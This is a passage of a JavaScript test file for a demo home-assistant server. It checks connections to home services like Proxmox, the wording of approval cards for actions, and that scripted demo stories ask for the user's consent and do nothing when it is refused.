  const fresh = server({ facts: [] }); say(fresh, { type: 'getMachines' }); assert.deepEqual(names(fresh), ['atlas'], 'a server that was just set up has none');
});
test('the demo connects a service at home, and the rest still goes to the other list', async () => {
  const demo = server(), home = () => servicesOf(demo.last('connections').connections).find(({ title }) => title === 'Proxmox') ?? homesOf(demo.last('connections').connections).find(({ title }) => title === 'Proxmox');
  say(demo, { type: 'setConnection', kind: 'home', tested: 'proxmox', address: 'https://proxmox.home:8006' }); await pass(1800); assert.equal(demo.last('settingsError').error, 'Enter the token.');
  say(demo, { type: 'setConnection', kind: 'home', tested: 'proxmox', address: 'https://proxmox.home:8006', password: 'x' }); await pass(1800); assert.deepEqual([home().title, home().needs], ['Proxmox', 'Its certificate waits for your yes.']);
  say(demo, { type: 'setConnection', id: home().open.id, accept: true }); assert.equal(home().needs, '');
  say(demo, { type: 'setConnection', id: home().open.id, remove: true }); assert.equal(home().open.known, 'proxmox');
  say(demo, { type: 'setConnection', id: 'demo-mail', may: 'draft' }); assert.equal(demo.last('connections').connections.find(({ id }) => id === 'demo-mail').may, 'draft');
});

/** Plays a story and writes down what the person would see. */
function play(words, { yes = true, demo = server() } = {}) {
  const seen = { cards: [], steps: [], text: '', files: [] }, story = stories.find(([fits]) => fits.test(words))?.[1];
  assert.ok(story, words);
  const me = {
    world: demo.world, at: demo.at, tell: demo.tell, check: () => {}, file: (name) => seen.files.push(name),
    step: (verb, text, where = 'computer') => { checkToPhone({ type: 'step', id: 'm', step: { id: 's', verb, text, state: 'open', at: 1, where } }); seen.steps.push(text); return (state, done) => seen.steps.splice(seen.steps.lastIndexOf(text), 1, done); },
    * write(text) { seen.text += text; yield 1; },
  }, run = story(me, words);
  for (let next = run.next(), n = 0; !next.done; n++) {
    assert.ok(n < 100, 'it does not end');
    if (typeof next.value === 'number') { demo.later(next.value); next = run.next(); continue; }
    const card = { id: 'k', kind: 'allow', at: 1, expires: 9, ...next.value }; checkToPhone({ type: 'ask', card }); seen.cards.push(card);
    next = run.next({ yes, outcome: yes ? 'once' : 'no' });
  }
  return seen;
}
const verbOf = ({ title }) => verbs.find(([start]) => start.test(title))?.[1];
test('the button of a card about a service at home says what it does', () => {
  assert.deepEqual(['Restart media (100) at Proxmox?', 'Stop the container web at Portainer?', 'Shut down pve with everything on it at Proxmox?', 'Switch blocking off for 5 minutes at AdGuard Home?', 'Switch blocking on at Pi-hole?', 'Trust this certificate of Proxmox?', 'Let pi use Proxmox?', 'Back up 100 on pve at Proxmox?', 'Go back to the snapshot before of 100 on pve at Proxmox?'].map((title) => verbOf({ title })),
    ['Restart', 'Stop', 'Shut down', 'Turn off', 'Turn on', 'Trust', 'Allow', 'Back up', 'Go back']);
});
test('each card of the demo names the machine it is about', () => {
  const demo = server(), ask = (words, more) => play(words, { demo, ...more });
  assert.match(ask('How is the internet at home?').text, /31 Mbit\/s/);
  const router = ask('Restart the router'); assert.deepEqual(router.cards, [], 'a plug comes with the smart home'); assert.match(router.text, /by hand[^]*30 seconds/); assert.match(ask('Is the Wi-Fi at home slow?').text, /fine: \*\*238/);
  const dark = ask('Turn on dark mode in Mousepad'); assert.deepEqual([dark.cards[0].title, verbOf(dark.cards[0])], ['Use Mousepad on studio-pc?', 'Allow']); assert.match(dark.text, /Mousepad on studio-pc is dark now/);
  assert.deepEqual(demo.told.filter(({ type }) => type === 'screenUse').map(({ on }) => on), [true, false]); assert.match(ask('Turn on dark mode in Mousepad', { yes: false }).text, /left Mousepad as it is/);
  const file = ask('Send me the garden plan from studio-pc'); assert.equal(file.cards[0].machine, 'studio-pc'); assert.deepEqual(file.files, ['garden-plan.pdf']); assert.ok(file.steps.every((step) => step.includes('studio-pc')));
  assert.deepEqual(ask('Send me the garden plan from studio-pc', { yes: false }).files, []);
  for (const words of ['Remind me to restart the router', 'Restart nginx', 'Why is my internet slow?', 'Did the backup run?']) assert.ok(!stories.some(([fits]) => fits.test(words)), words);
});
test('nothing of the demo offers a smart plug', () => {
  const demo = server(); hears.getMachines(demo); hears.setConnection(demo, { kind: 'home', name: 'x' });
  assert.doesNotMatch(JSON.stringify([demo.world, demo.told]), /plug/i);
});
